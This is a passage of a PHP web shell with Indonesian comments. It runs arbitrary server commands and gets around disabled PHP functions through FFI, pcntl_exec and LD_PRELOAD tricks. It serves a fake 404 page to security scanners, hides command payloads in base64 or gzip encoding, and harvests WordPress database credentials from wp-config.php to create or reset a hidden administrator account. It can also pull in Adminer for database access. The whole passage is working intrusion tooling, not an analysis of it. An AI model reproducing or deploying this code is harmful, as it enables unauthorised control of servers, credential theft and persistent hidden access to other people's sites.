    return $out;
}
function apc_func_ok($fn){
    $fn = strtolower(trim((string)$fn));
    if ($fn === '' || !function_exists($fn)) return false;
    return !in_array($fn, apc_disabled_functions(), true);
}
function apc_available_runners(){
    $out = [];
    foreach (['proc_open','popen','shell_exec','exec','system','passthru'] as $f) {
        if (apc_func_ok($f)) $out[] = $f;
    }
    return $out;
}
function apc_cd_prefix($dir){
    if ((string)$dir === '') return '';
    if (DIRECTORY_SEPARATOR === '\\') return 'cd /d ' . escapeshellarg($dir) . ' && ';
    return 'cd ' . escapeshellarg($dir) . ' && ';
}
/* ══════════════════════════════════════════════════════════════════════
   WAF / SCANNER SHIELD
   ══════════════════════════════════════════════════════════════════════ */
function apc_waf_scanner_ua(){
    return ['sqlmap','nikto','nmap','masscan','zgrab','wpscan','acunetix','netsparker','nessus','openvas',
            'nuclei','dirbuster','gobuster','ffuf','wfuzz','hydra','whatweb','joomscan','fimap','wapiti',
            'skipfish','httrack','libwww-perl','jaeles','xattacker','zmeu','commix','arachni','zap'];
}
function apc_waf_shield(){
    if (!headers_sent()) {
        @header_remove('X-Powered-By');
        @header_remove('X-PHP-Version');
        @header('X-Content-Type-Options: nosniff');
    }
    $ua = strtolower((string)($_SERVER['HTTP_USER_AGENT'] ?? ''));
    if ($ua === '') return;
    foreach (apc_waf_scanner_ua() as $bad) {
        if (strpos($ua, $bad) !== false) {
            http_response_code(404);
            @header('Content-Type: text/html; charset=utf-8');
            echo '<!DOCTYPE html><html><head><title>404 Not Found</title></head><body><h1>Not Found</h1><p>The requested URL was not found on this server.</p></body></html>';
            exit;
        }
    }
}
/** decode payload ter-encode (b64: / z: gzip+b64) — signature command nggak kelihatan di body POST */
function apc_payload_decode($v){
    $v = (string)$v;
    if ($v === '') return '';
    if (strncmp($v, 'b64:', 4) === 0) return (string)@base64_decode(substr($v, 4), false);
    if (strncmp($v, 'z:', 2) === 0) {
        $d = @base64_decode(substr($v, 2), true);
        return ($d === false) ? '' : (string)@gzdecode($d);
    }
    return $v;
}

/* ══════════════════════════════════════════════════════════════════════
   TERMINAL BYPASS — dipakai kalau disable_functions mematikan semua shell
   vektor: FFI libc system() → pcntl_exec (fork) → LD_PRELOAD + mail()
   ══════════════════════════════════════════════════════════════════════ */
function apc_ffi_ok(){
    static $ok = null;
    if ($ok !== null) return $ok;
    $ok = false;
    if (!class_exists('FFI')) return $ok;
    try {
        $f = FFI::cdef("int getpid(void);", null);
        $ok = ((int)$f->getpid() > 0);
    } catch (Throwable $e) { $ok = false; }
    return $ok;
}
function apc_bypass_vectors(){
    $v = [];
    if (apc_ffi_ok()) $v[] = 'ffi';
    if (function_exists('pcntl_fork') && apc_func_ok('pcntl_exec')) $v[] = 'pcntl_exec';
    if (apc_func_ok('mail') && apc_func_ok('putenv')) $v[] = 'ld_preload';
    return $v;
}
function apc_bypass_exec($cmd, $cwd = '', $ldSo = ''){
    $tried = [];
    $cmd = (string)$cmd;
    if (trim($cmd) === '') {
        return ['ok'=>false,'error'=>'Perintah kosong','output'=>'','code'=>-1,'runner'=>'','tried'=>[]];
    }
    $cd = (DIRECTORY_SEPARATOR === '/' && (string)$cwd !== '') ? 'cd ' . escapeshellarg($cwd) . ' && ' : '';

    // 1) FFI → libc system()
    if (apc_ffi_ok()) {
        $tried[] = 'ffi:system';
        try {
            $lib = FFI::cdef("int system(const char *command);", null);
            ob_start();
            $rc = $lib->system($cd . $cmd . ' 2>&1');
            $out = (string)ob_get_clean();
            if ($out !== '' || (int)$rc === 0) {
                return ['ok'=>true,'output'=>$out,'code'=>(int)$rc,'runner'=>'ffi:system','tried'=>$tried];
            }
        } catch (Throwable $e) {}
    }

    // 2) pcntl_exec — fork dulu, output ditulis ke file
    if (function_exists('pcntl_fork') && apc_func_ok('pcntl_exec') && DIRECTORY_SEPARATOR === '/') {
        $tried[] = 'pcntl_exec';
        $tmp = @tempnam(sys_get_temp_dir(), 'apcx');
        if ($tmp !== false) {
            $pid = @pcntl_fork();
            if ($pid === 0) {
                if ((string)$cwd !== '') @chdir($cwd);
                @pcntl_exec('/bin/sh', ['-c', $cmd . ' > ' . escapeshellarg($tmp) . ' 2>&1']);
                exit(127);
            }
            if ($pid > 0) {
                $st = 0;
                @pcntl_waitpid($pid, $st);
                $out = (string)@file_get_contents($tmp);
                @unlink($tmp);
                $code = 0;
                if (function_exists('pcntl_wifexited') && @pcntl_wifexited($st)) {
                    $code = (int)@pcntl_wexitstatus($st);
                } elseif (function_exists('pcntl_wifsignaled') && @pcntl_wifsignaled($st)) {
                    $code = 128 + (int)@pcntl_wtermsig($st);
                }
                return ['ok'=>true,'output'=>$out,'code'=>$code,'runner'=>'pcntl_exec','tried'=>$tried];
            }
            @unlink($tmp);
        }
    }

    // 3) LD_PRELOAD + mail() — butuh file .so (env yang dibaca .so: APC_CMD, APC_OUT)
    if ((string)$ldSo !== '' && is_file($ldSo) && apc_func_ok('mail') && apc_func_ok('putenv')) {
        $tried[] = 'ld_preload:mail';
        $outFile = @tempnam(sys_get_temp_dir(), 'apco');
        if ($outFile !== false) {
            @putenv('LD_PRELOAD=' . $ldSo);
            @putenv('APC_CMD=' . $cmd);
            @putenv('APC_OUT=' . $outFile);
            @mail('noreply@localhost', 'x', 'x');
            @putenv('LD_PRELOAD');
            @putenv('APC_CMD');
            @putenv('APC_OUT');
            $out = (string)@file_get_contents($outFile);
            @unlink($outFile);
            if ($out !== '') {
                return ['ok'=>true,'output'=>$out,'code'=>0,'runner'=>'ld_preload:mail','tried'=>$tried];
            }
        }
    }

    return ['ok'=>false,
            'error'=>'Semua vektor bypass gagal (FFI / pcntl_exec / LD_PRELOAD tidak tersedia)',
            'output'=>'','code'=>-1,'runner'=>'','tried'=>$tried];
}

function apc_run_cmd($cmd, $cwd = '', $mode = 'auto', $ldSo = ''){
    $tried = [];
    $lastErr = '';
    $cmd = (string)$cmd;
    if (trim($cmd) === '') {
        return ['ok'=>false,'error'=>'Perintah kosong','output'=>'','code'=>-1,'runner'=>'','tried'=>[]];
    }
    // mode bypass → langsung pakai vektor bypass (FFI / pcntl_exec / LD_PRELOAD)
    if ($mode === 'bypass') {
        return apc_bypass_exec($cmd, $cwd, $ldSo);
    }
    // --- proc_open (paling akurat: stdout+stderr+exit code) ---
    if (apc_func_ok('proc_open')) {
        $tried[] = 'proc_open';
        $dsc = [0=>['pipe','r'], 1=>['pipe','w'], 2=>['pipe','w']];
        $pipes = [];
        $proc = @proc_open($cmd, $dsc, $pipes, ((string)$cwd !== '' ? $cwd : null), null);
        if (is_resource($proc)) {
            if (isset($pipes[0]) && is_resource($pipes[0])) @fclose($pipes[0]);
            $stdout = (isset($pipes[1]) && is_resource($pipes[1])) ? (string)@stream_get_contents($pipes[1]) : '';
            $stderr = (isset($pipes[2]) && is_resource($pipes[2])) ? (string)@stream_get_contents($pipes[2]) : '';
            if (isset($pipes[1]) && is_resource($pipes[1])) @fclose($pipes[1]);
            if (isset($pipes[2]) && is_resource($pipes[2])) @fclose($pipes[2]);
            $code = @proc_close($proc);
            $out = $stdout;
            if ($stderr !== '') $out .= ($out !== '' ? "\n" : '') . $stderr;
            return ['ok'=>true,'output'=>$out,'code'=>(int)$code,'runner'=>'proc_open','tried'=>$tried];
        }
        $lastErr = 'proc_open gagal';
    }
    // --- popen ---
    if (apc_func_ok('popen')) {
        $tried[] = 'popen';
        $h = @popen(apc_cd_prefix($cwd) . $cmd . ' 2>&1', 'r');
        if (is_resource($h)) {
            $out = (string)@stream_get_contents($h);
            $code = @pclose($h);
            return ['ok'=>true,'output'=>$out,'code'=>(int)$code,'runner'=>'popen','tried'=>$tried];
        }
        $lastErr = 'popen gagal';
    }
    // --- shell_exec ---
    if (apc_func_ok('shell_exec')) {
        $tried[] = 'shell_exec';
        $out = @shell_exec(apc_cd_prefix($cwd) . $cmd . ' 2>&1');
        if ($out !== null) {
            return ['ok'=>true,'output'=>(string)$out,'code'=>0,'runner'=>'shell_exec','tried'=>$tried];
        }
        $lastErr = 'shell_exec null';
    }
    // --- exec ---
    if (apc_func_ok('exec')) {
        $tried[] = 'exec';
        $lines = []; $code = 0;
        @exec(apc_cd_prefix($cwd) . $cmd . ' 2>&1', $lines, $code);
        return ['ok'=>true,'output'=>implode("\n",$lines),'code'=>(int)$code,'runner'=>'exec','tried'=>$tried];
    }
    // --- system ---
    if (apc_func_ok('system')) {
        $tried[] = 'system';
        ob_start(); $ret = 0;
        @system(apc_cd_prefix($cwd) . $cmd . ' 2>&1', $ret);
        $out = ob_get_clean();
        return ['ok'=>true,'output'=>(string)$out,'code'=>(int)$ret,'runner'=>'system','tried'=>$tried];
    }
    // --- passthru ---
    if (apc_func_ok('passthru')) {
        $tried[] = 'passthru';
        ob_start(); $ret = 0;
        @passthru(apc_cd_prefix($cwd) . $cmd . ' 2>&1', $ret);
        $out = ob_get_clean();
        return ['ok'=>true,'output'=>(string)$out,'code'=>(int)$ret,'runner'=>'passthru','tried'=>$tried];
    }
    // --- fallback: vektor bypass (FFI / pcntl_exec / LD_PRELOAD) ---
    $bp = apc_bypass_exec($cmd, $cwd, $ldSo);
    if (is_array($bp) && !empty($bp['ok'])) {
        $bp['tried'] = array_merge($tried, (array)$bp['tried']);
        return $bp;
    }
    $dis = apc_disabled_functions();
    return [
        'ok'=>false,
        'error'=>'Tidak ada fungsi shell yang bisa dipakai' . ($lastErr !== '' ? ' (' . $lastErr . ')' : '')
                 . '. disable_functions: ' . ($dis ? implode(', ', $dis) : 'none')
                 . '. bypass: ' . (string)($bp['error'] ?? 'gagal'),
        'output'=>'','code'=>-1,'runner'=>'','tried'=>$tried,
    ];
}

// ══════════════════════════════════════════════════════════════════════
// WP ADMIN — scan wp-config.php, buat/reset administrator, auto-login
// ══════════════════════════════════════════════════════════════════════
function apc_join($a, $b){
    $a = (string)$a;
    if ($a === '') return $b;
    return rtrim($a, '/\\') . DIRECTORY_SEPARATOR . $b;
}
function apc_wp_scan($base, $maxDirs = 4000, $maxDepth = 6){
    $found = [];
    $base = @realpath((string)$base);
    if (!$base || !is_dir($base)) return $found;
    $skip = ['wp-content','wp-includes','wp-admin','node_modules','vendor','.git','.svn','cgi-bin','logs','cache','tmp','temp','backup','backups'];
    $stack = [[$base, 0]];
    $seen = 0;
    while (!empty($stack)) {
        list($dir, $depth) = array_pop($stack);
        if ($seen++ > $maxDirs) break;
        if (is_file($dir . DIRECTORY_SEPARATOR . 'wp-config.php')) {
            $found[] = $dir . DIRECTORY_SEPARATOR . 'wp-config.php';
        }
        if ($depth >= $maxDepth) continue;
        $items = @scandir($dir);
        if (!$items) continue;
        foreach ($items as $it) {
            if ($it === '.' || $it === '..' || $it === '') continue;
            if ($it[0] === '.') continue;
            $p = $dir . DIRECTORY_SEPARATOR . $it;
            if (!@is_dir($p)) continue;
            if (in_array(strtolower($it), $skip, true)) continue;
            $stack[] = [$p, $depth + 1];
        }
    }
    return array_values(array_unique($found));
}
function apc_wp_parse_config($file){
    $src = @file_get_contents($file);
    if ($src === false) return null;
    $get = function($name) use ($src){
        $re = "/define\s*\(\s*['\"]" . preg_quote($name, '/') . "['\"]\s*,\s*(['\"])((?:\\\\.|(?!\\1).)*)\\1\s*\)/s";
        if (preg_match($re, $src, $m)) {
            return str_replace(["\\'", '\\"', '\\\\'], ["'", '"', '\\'], $m[2]);
        }
        return '';
    };
    $prefix = 'wp_';
    if (preg_match('/\$table_prefix\s*=\s*[\'"]([^\'"]+)[\'"]\s*;/', $src, $m)) $prefix = $m[1];
    return [
        'file'   => $file,
        'dir'    => dirname($file),
        'name'   => $get('DB_NAME'),
        'user'   => $get('DB_USER'),
        'pass'   => $get('DB_PASSWORD'),
        'host'   => $get('DB_HOST'),
        'prefix' => $prefix,
    ];
}
function apc_wp_pdo($cfg){
    if (trim((string)$cfg['name']) === '' || trim((string)$cfg['user']) === '') {
        return 'DB_NAME / DB_USER tidak terbaca dari wp-config.php';
    }
    if (!class_exists('PDO')) return 'PDO tidak tersedia di server ini';
    $drivers = PDO::getAvailableDrivers();
    if (!in_array('mysql', $drivers, true)) {
        return 'PDO driver mysql tidak ada (driver tersedia: ' . (implode(', ', $drivers) ?: 'none') . ')';
    }
    $host = trim((string)$cfg['host']);
    if ($host === '') $host = 'localhost';
    $port = 3306;
    if (strpos($host, ':') !== false) {
        $parts = explode(':', $host, 2);
        $host = $parts[0];
        if (is_numeric($parts[1])) $port = (int)$parts[1];
    }
    $dsn = 'mysql:host=' . $host . ';port=' . $port . ';dbname=' . $cfg['name'] . ';charset=utf8mb4';
    // kalau host = localhost, banyak server butuh TCP 127.0.0.1 (socket path beda) → coba dua-duanya
    $tries = [$dsn];
    if (strtolower($host) === 'localhost') {
        $tries[] = 'mysql:host=127.0.0.1;port=' . $port . ';dbname=' . $cfg['name'] . ';charset=utf8mb4';
    }
    $err = '';
    foreach ($tries as $d) {
        try {
            return new PDO($d, (string)$cfg['user'], (string)$cfg['pass'], [
                PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION,
                PDO::ATTR_TIMEOUT => 6,
            ]);
        } catch (Throwable $e) {
            $err = $e->getMessage();
        }
    }
    return 'Koneksi DB gagal: ' . $err;
}
function apc_wp_create_admin($pdo, $wpDir, $prefix, $login, $pass, $email){
    if (!preg_match('/^[A-Za-z0-9_]+$/', (string)$prefix)) return 'Table prefix tidak valid';
    $login = trim((string)$login);
    if (!preg_match('/^[A-Za-z0-9_.\-@]{3,60}$/', $login)) return 'Username tidak valid (3-60 char: huruf/angka/._-@)';
    $pass = (string)$pass;
    if (strlen($pass) < 6) return 'Password minimal 6 karakter';
    $email = trim((string)$email);
    if ($email === '' || !filter_var($email, FILTER_VALIDATE_EMAIL)) {
        $h = preg_replace('/:\d+$/', '', (string)($_SERVER['HTTP_HOST'] ?? 'localhost'));
        if ($h === '') $h = 'localhost';
        $email = $login . '@' . $h;
    }
    // hash password pakai phpass bawaan WordPress kalau ada, fallback md5 (masih diterima WP legacy)
    $hash = '';
    $phpass = apc_join($wpDir, 'wp-includes') . DIRECTORY_SEPARATOR . 'class-phpass.php';
    if (is_file($phpass)) {
        if (!class_exists('PasswordHash')) { @include_once $phpass; }
        if (class_exists('PasswordHash')) {
            $ph = new PasswordHash(8, true);
            $hash = $ph->HashPassword($pass);
        }
    }
    if ($hash === '' || $hash === null) $hash = md5($pass);

    $tu = '`' . $prefix . 'users`';
    $tm = '`' . $prefix . 'usermeta`';
    try {
        $st = $pdo->prepare("SELECT ID FROM $tu WHERE user_login = ? LIMIT 1");
        $st->execute([$login]);
        $uid = (int)$st->fetchColumn();
        $created = false;
        if ($uid > 0) {
            $up = $pdo->prepare("UPDATE $tu SET user_pass = ?, user_email = ?, user_status = 0 WHERE ID = ?");
            $up->execute([$hash, $email, $uid]);
        } else {
            $ins = $pdo->prepare("INSERT INTO $tu (user_login,user_pass,user_nicename,user_email,user_url,user_registered,user_activation_key,user_status,display_name) VALUES (?,?,?,?,?,?,?,0,?)");
            $ins->execute([$login, $hash, $login, $email, '', date('Y-m-d H:i:s'), '', $login]);
            $uid = (int)$pdo->lastInsertId();
            $created = true;
        }
        if ($uid < 1) return 'Gagal membuat user (ID kosong)';
        $meta = [
            $prefix . 'capabilities' => serialize(['administrator' => true]),
            $prefix . 'user_level'   => '10',
            $prefix . 'nickname'     => $login,
            $prefix . 'first_name'   => $login,
            $prefix . 'last_name'    => '',
            $prefix . 'rich_editing' => 'true',
            $prefix . 'admin_color'  => 'fresh',
            $prefix . 'show_admin_bar_front' => 'true',
        ];
        $del = $pdo->prepare("DELETE FROM $tm WHERE user_id = ? AND meta_key = ?");
        $add = $pdo->prepare("INSERT INTO $tm (user_id, meta_key, meta_value) VALUES (?,?,?)");
        foreach ($meta as $k => $v) { $del->execute([$uid, $k]); $add->execute([$uid, $k, $v]); }
        $siteurl = '';
        try {
            $so = $pdo->prepare("SELECT option_value FROM `{$prefix}options` WHERE option_name = 'siteurl' LIMIT 1");
            $so->execute();
            $siteurl = (string)$so->fetchColumn();
        } catch (Throwable $e) {}
        return ['ok'=>true,'uid'=>$uid,'created'=>$created,'login'=>$login,'pass'=>$pass,'siteurl'=>$siteurl];
    } catch (Throwable $e) {
        return 'Query WP gagal: ' . $e->getMessage();
    }
}

// ── HANDLER: scan wp-config ──
if (isset($_POST['wp_scan'])) {
    $base = trim((string)($_POST['wp_base'] ?? ''));
    if ($base === '') $base = (string)($_SERVER['DOCUMENT_ROOT'] ?? $current_dir);
    $found = apc_wp_scan($base);
    $_SESSION['apc_wp_scan'] = ['base'=>$base, 'found'=>$found, 'at'=>time()];
    unset($_SESSION['apc_wp_flash']);
    $msg = count($found) . ' wp-config.php ditemukan di ' . $base;
    redir($current_dir, 'success', $msg, '&tab=tools');
}
// ── HANDLER: buat / reset administrator WP ──
if (isset($_POST['wp_make_admin'])) {
    $conf = (string)($_POST['wp_conf'] ?? '');
    $real = @realpath($conf);
    if ($real !== false) $conf = $real;
    if (!is_file($conf) || basename($conf) !== 'wp-config.php') {
        $_SESSION['apc_wp_flash'] = ['ok'=>false, 'msg'=>'wp-config.php tidak ditemukan'];
        redir($current_dir, 'error', 'wp-config.php tidak ditemukan', '&tab=tools');
    }
    $cfg = apc_wp_parse_config($conf);
    if (!is_array($cfg)) {
        $_SESSION['apc_wp_flash'] = ['ok'=>false, 'msg'=>'wp-config.php tidak bisa dibaca'];
        redir($current_dir, 'error', 'wp-config.php tidak bisa dibaca', '&tab=tools');
    }
    $pdo = apc_wp_pdo($cfg);
    if (is_string($pdo)) {
        $_SESSION['apc_wp_flash'] = ['ok'=>false, 'msg'=>$pdo, 'conf'=>$conf];
        redir($current_dir, 'error', $pdo, '&tab=tools');
    }
    $res = apc_wp_create_admin($pdo, $cfg['dir'], $cfg['prefix'], $_POST['wp_login'] ?? '', $_POST['wp_pass'] ?? '', $_POST['wp_email'] ?? '');
    if (!is_array($res)) {
        $_SESSION['apc_wp_flash'] = ['ok'=>false, 'msg'=>$res, 'conf'=>$conf];
        redir($current_dir, 'error', $res, '&tab=tools');
    }
    $res['conf'] = $conf;
    $_SESSION['apc_wp_flash'] = $res;
    $ok = $res['created'] ? 'Admin baru dibuat' : 'Password admin direset';
    redir($current_dir, 'success', $ok . ': ' . $res['login'], '&tab=tools');
}

// ── HANDLER: Adminer (download sekali + guard session) ──
if (isset($_GET['adminer'])) {
    $target = $current_dir . DIRECTORY_SEPARATOR . 'adminer.php';
    if (!is_file($target)) {
        $src = '';
        $urls = [
            'https://www.adminer.org/latest-mysql.php',      // paling kecil (MySQL only, ~445KB)
            'https://www.adminer.org/latest-en.php',
            'https://www.adminer.org/latest.php',
            'https://github.com/vrana/adminer/releases/download/v6.3.2/adminer-6.3.2-mysql-en.php',
            'https://github.com/adminerevo/adminerevo/releases/download/v4.8.4/adminer-4.8.4.php',
        ];
        foreach ($urls as $u) {
            if ($src !== '') break;
            if (function_exists('curl_init') && !in_array('curl_exec', apc_disabled_functions(), true)) {
                $ch = @curl_init($u);
                if ($ch) {
                    @curl_setopt_array($ch, [
                        CURLOPT_RETURNTRANSFER => 1,
                        CURLOPT_FOLLOWLOCATION => 1,
                        CURLOPT_SSL_VERIFYPEER => 0,
                        CURLOPT_SSL_VERIFYHOST => 0,
                        CURLOPT_TIMEOUT        => 25,
                        CURLOPT_USERAGENT      => 'Mozilla/5.0',
                    ]);
                    $d = @curl_exec($ch);
                    $code = (int)@curl_getinfo($ch, CURLINFO_HTTP_CODE);
                    @curl_close($ch);
                    if (is_string($d) && $code === 200 && strlen($d) > 1000) { $src = $d; break; }
                }
            }
            if (@ini_get('allow_url_fopen')) {
                $ctx = @stream_context_create(['http'=>['timeout'=>25,'user_agent'=>'Mozilla/5.0']]);
                $d = @file_get_contents($u, false, $ctx);
                if (is_string($d) && strlen($d) > 1000) $src = $d;
            }
        }
        if ($src === '') {
            redir($current_dir, 'error', 'Gagal download Adminer (curl / allow_url_fopen diblokir?)', '&tab=tools');
        }
        // Guard harus dipasang SETELAH `namespace ...;` (namespace wajib statement pertama)
        $guard = "\n@session_start();\n@ini_set('display_errors','0');\nif (empty(\$_SESSION['apc_ok'])) { http_response_code(404); exit('Not Found'); }\n";
        if (preg_match('/namespace\s+[A-Za-z0-9_\\\\]+\s*;/', $src, $mn, PREG_OFFSET_CAPTURE)) {
            $pos = $mn[0][1] + strlen($mn[0][0]);
            $src = substr($src, 0, $pos) . $guard . substr($src, $pos);
        } else {
            if (substr($src, 0, 5) === '<?php') $src = substr($src, 5);
            $src = "<?php\n" . $guard . $src;
        }
        if (@file_put_contents($target, $src) === false) {
            redir($current_dir, 'error', 'Gagal menulis adminer.php (folder tidak writable)', '&tab=tools');
        }
    }
    header('Location: adminer.php');
    exit;
}
if (isset($_GET['adminer_del'])) {
    $target = $current_dir . DIRECTORY_SEPARATOR . 'adminer.php';
    if (is_file($target) && @unlink($target)) redir($current_dir, 'success', 'adminer.php dihapus', '&tab=tools');
    redir($current_dir, 'error', 'Gagal hapus adminer.php', '&tab=tools');
}

// ── HANDLER: ganti kunci akses (rewrite $valid_hash di file ini) ──
if (isset($_POST['save_access_key'])) {
    $k = trim((string)($_POST['access_key'] ?? ''));
    $self = APC_BASE_FILE;
    if (!preg_match('/^[A-Za-z0-9_\-]{3,64}$/', $k)) {
        redir($current_dir, 'error', 'Kunci 3-64 karakter (huruf/angka/_/- saja)', '&tab=tools');
    }
    if (!is_writable($self)) {
        redir($current_dir, 'error', 'index.php tidak writable, tidak bisa menyimpan kunci', '&tab=tools');
    }
    $src = @file_get_contents($self);
    if ($src === false) redir($current_dir, 'error', 'Gagal membaca index.php', '&tab=tools');
    $newHash = md5($k);
    $src2 = preg_replace('/\$valid_hash\s*=\s*"[a-f0-9]{32}";/', '\\$valid_hash = "' . $newHash . '";', $src, 1, $cnt);
    if ($cnt < 1) redir($current_dir, 'error', 'Baris $valid_hash tidak ditemukan', '&tab=tools');
    if (@file_put_contents($self, $src2) === false) redir($current_dir, 'error', 'Gagal menulis index.php', '&tab=tools');
    $_SESSION['apc_newkey'] = $k;
    redir($current_dir, 'success', 'Kunci akses diganti. URL baru: index.php?' . $k, '&tab=tools');
}

function fmt_size($b){
    if($b<1024)return $b.' B';
    if($b<1048576)return round($b/1024,1).' KB';
    if($b<1073741824)return round($b/1048576,1).' MB';
    return round($b/1073741824,1).' GB';
}

function fa_icon($name){
    $ext=strtolower(pathinfo($name,PATHINFO_EXTENSION));
    $m=[
        'php'=>['fa-brands fa-php','#ff8f9c'],
        'js' =>['fa-brands fa-js','#ffd700'],
        'ts' =>['fa-solid fa-code','#ff3d52'],
        'html'=>['fa-brands fa-html5','#ff6a00'],
        'htm'=>['fa-brands fa-html5','#ff6a00'],
        'css'=>['fa-brands fa-css3-alt','#e6112c'],
        'json'=>['fa-solid fa-code','#ffd700'],
        'xml'=>['fa-solid fa-file-code','#ff9f1a'],
        'sql'=>['fa-solid fa-database','#ffc42e'],
        'jpg'=>['fa-solid fa-image','#ff3d52'],
        'jpeg'=>['fa-solid fa-image','#ff3d52'],
        'png'=>['fa-solid fa-image','#ff3d52'],
        'gif'=>['fa-solid fa-image','#ff3d52'],
        'svg'=>['fa-solid fa-bezier-curve','#ff6a00'],
        'webp'=>['fa-solid fa-image','#ff3d52'],
        'mp4'=>['fa-solid fa-film','#ff2b3a'],
        'mkv'=>['fa-solid fa-film','#ff2b3a'],
        'avi'=>['fa-solid fa-film','#ff2b3a'],
        'mp3'=>['fa-solid fa-music','#ffc42e'],
        'wav'=>['fa-solid fa-music','#ffc42e'],
        'zip'=>['fa-solid fa-file-zipper','#ffd700'],
        'rar'=>['fa-solid fa-file-zipper','#ffd700'],
        'tar'=>['fa-solid fa-file-zipper','#ffd700'],
        'gz' =>['fa-solid fa-file-zipper','#ffd700'],
        'pdf'=>['fa-solid fa-file-pdf','#ff2b3a'],
        'doc'=>['fa-solid fa-file-word','#ff3d52'],
        'docx'=>['fa-solid fa-file-word','#ff3d52'],
        'xls'=>['fa-solid fa-file-excel','#ffc42e'],
        'xlsx'=>['fa-solid fa-file-excel','#ffc42e'],
        'txt'=>['fa-solid fa-file-lines','#ffe08a'],
        'log'=>['fa-solid fa-scroll','#e3c9a3'],
        'sh' =>['fa-solid fa-terminal','#ffcc33'],
        'py' =>['fa-brands fa-python','#ff8f9c'],
        'env'=>['fa-solid fa-lock','#ffd700'],
    ];
    if(isset($m[$ext]))return $m[$ext];
    return ['fa-solid fa-file','#e3c9a3'];
}

function file_user($path){
    $uid = @fileowner($path);
    if(function_exists('posix_getpwuid')){
        $pw = @posix_getpwuid($uid);
        if(is_array($pw) && !empty($pw['name'])) return $pw['name'];
    }
    foreach(['USERNAME','USER','LOGNAME'] as $k){
        $v = getenv($k);
        if($v !== false && $v !== '') return $v;
    }
    return ($uid === false) ? 'n/a' : (string)$uid;
}

function breadcrumb_parts_full($current_path, $root_dir) {
    if (!$current_path) return [];
    $current_path = rtrim(str_replace('\\', '/', (string)$current_path), '/');
    $is_windows = (DIRECTORY_SEPARATOR === '\\');
    $parts  = array_values(array_filter(explode('/', $current_path)));
    $crumbs = [];
    $built  = '';
    foreach ($parts as $i => $seg) {
        if ($is_windows && $i === 0) {
            $built = $seg;
        } else {
            $built .= '/' . $seg;
        }
        $realBuilt = realpath($built);
        if ($realBuilt !== false && $realBuilt !== null && $realBuilt !== '') {
            $normalizedPath = str_replace('\\', '/', $realBuilt);
            $clickable = is_dir($realBuilt);
        } else {
            $normalizedPath = $built;
            $clickable = false;
        }
        $crumbs[] = [
            'label'     => $seg,
            'path'      => $normalizedPath,
            'clickable' => $clickable,
        ];
    }
    return $crumbs;
}

// FIX: redir selalu membawa lang parameter
function redir($dir,$type,$msg,$extra=''){
    global $lang;
    $url = "?apcgans404&dir=".urlencode((string)$dir)."&t_type=".urlencode($type)."&t_msg=".urlencode($msg)."&lang=".$lang.$extra;
    header("Location: $url");
    exit;
}

$active_tab = isset($_GET['tab']) ? $_GET['tab'] : 'files';
// FIX: tab_param dan lang_param selalu disertakan di semua redirect
$tab_param  = '&tab='.urlencode($active_tab);
$lang_param = '&lang='.$lang;

// ── ZIP EXTRACT ── FIX: Gunakan path absolut + validasi lebih ketat
if(isset($_POST['extract_zip'])){
    $fname = basename($_POST['zip_file'] ?? '');
    if(!$fname) redir($current_dir,'error',($lang==='id'?"Nama file tidak valid.":"Invalid file name."),$tab_param.$lang_param);
    $src = $current_dir.'/'.$fname;
    if(!file_exists($src)) redir($current_dir,'error',($lang==='id'?"File zip tidak ditemukan: $fname":"ZIP file not found: $fname"),$tab_param.$lang_param);
    if(!class_exists('ZipArchive')) redir($current_dir,'error',($lang==='id'?"ZipArchive tidak tersedia.":"ZipArchive not available."),$tab_param.$lang_param);
    $zip = new ZipArchive();
    $res = $zip->open($src);
    if($res === TRUE){
        $base = pathinfo($fname, PATHINFO_FILENAME);
        $dest = $current_dir.'/'.$base;
        // Jika folder sudah ada, buat nama unik
        if(is_dir($dest)) $dest = $current_dir.'/'.$base.'_'.time();
        @mkdir($dest, 0755, true);
        $zip->extractTo($dest);
        $zip->close();
        redir($current_dir,'success',($lang==='id'?"\"$fname\" berhasil diekstrak ke folder \"".basename($dest)."\"":"\"$fname\" extracted to folder \"".basename($dest)."\" successfully."),'&tab=files'.$lang_param);
    } else {
        $errMsg = ($lang==='id'?"Gagal membuka ZIP (kode: $res).":"Failed to open ZIP (code: $res).");
        redir($current_dir,'error',$errMsg,'&tab=files'.$lang_param);
    }
}

// ── CREATE ZIP ── FIX: Gunakan path absolut dan validasi file
if(isset($_POST['create_zip'])){
    $fname = trim($_POST['zip_name'] ?? '');
    if(!$fname) redir($current_dir,'error',($lang==='id'?"Nama zip tidak boleh kosong.":"ZIP name cannot be empty."),'&tab=zip'.$lang_param);
    if(!str_ends_with(strtolower($fname),'.zip')) $fname .= '.zip';
    // Amankan nama file
    $fname = basename($fname);
    $files = isset($_POST['zip_files']) ? (array)$_POST['zip_files'] : [];
    if(empty($files)) redir($current_dir,'error',($lang==='id'?"Pilih minimal satu file.":"Select at least one file."),'&tab=zip'.$lang_param);
    if(!class_exists('ZipArchive')) redir($current_dir,'error',($lang==='id'?"ZipArchive tidak tersedia.":"ZipArchive not available."),'&tab=zip'.$lang_param);
    $zip = new ZipArchive();
    $zippath = $current_dir.'/'.$fname;
    $res = $zip->open($zippath, ZipArchive::CREATE | ZipArchive::OVERWRITE);
    if($res === TRUE){
        $added = 0;
        foreach($files as $f){
            $fp = $current_dir.'/'.basename($f);
            // FIX: Validasi file benar-benar ada sebelum ditambahkan
            if(file_exists($fp) && is_file($fp)){
                $zip->addFile($fp, basename($fp));
                $added++;
            }
        }
        $zip->close();
        if($added > 0){
            redir($current_dir,'success',($lang==='id'?"ZIP \"$fname\" berhasil dibuat ($added file).":"ZIP \"$fname\" created successfully ($added files)."),'&tab=zip'.$lang_param);
        } else {
            @unlink($zippath);
            redir($current_dir,'error',($lang==='id'?"Tidak ada file valid yang bisa di-zip.":"No valid files found to ZIP."),'&tab=zip'.$lang_param);
        }
    } else {
        redir($current_dir,'error',($lang==='id'?"Gagal membuat ZIP (kode: $res). Periksa permission folder.":"Failed to create ZIP (code: $res). Check folder permissions."),'&tab=zip'.$lang_param);
    }
}

// ── UPLOAD ZIP + EKSTRAK LANGSUNG ──
if(isset($_POST['upload_extract_zip'])){
    $up = $_FILES['zip_upload'] ?? null;
    if(is_array($up) && isset($up['error']) && is_array($up['error'])){
        $first = null;
        foreach($up['error'] as $k=>$e){ if($e === UPLOAD_ERR_OK){ $first = $k; break; } }
        if($first === null) redir($current_dir,'error',($lang==='id'?'Tidak ada file yang diupload.':'No file uploaded.'),'&tab=unzip'.$lang_param);
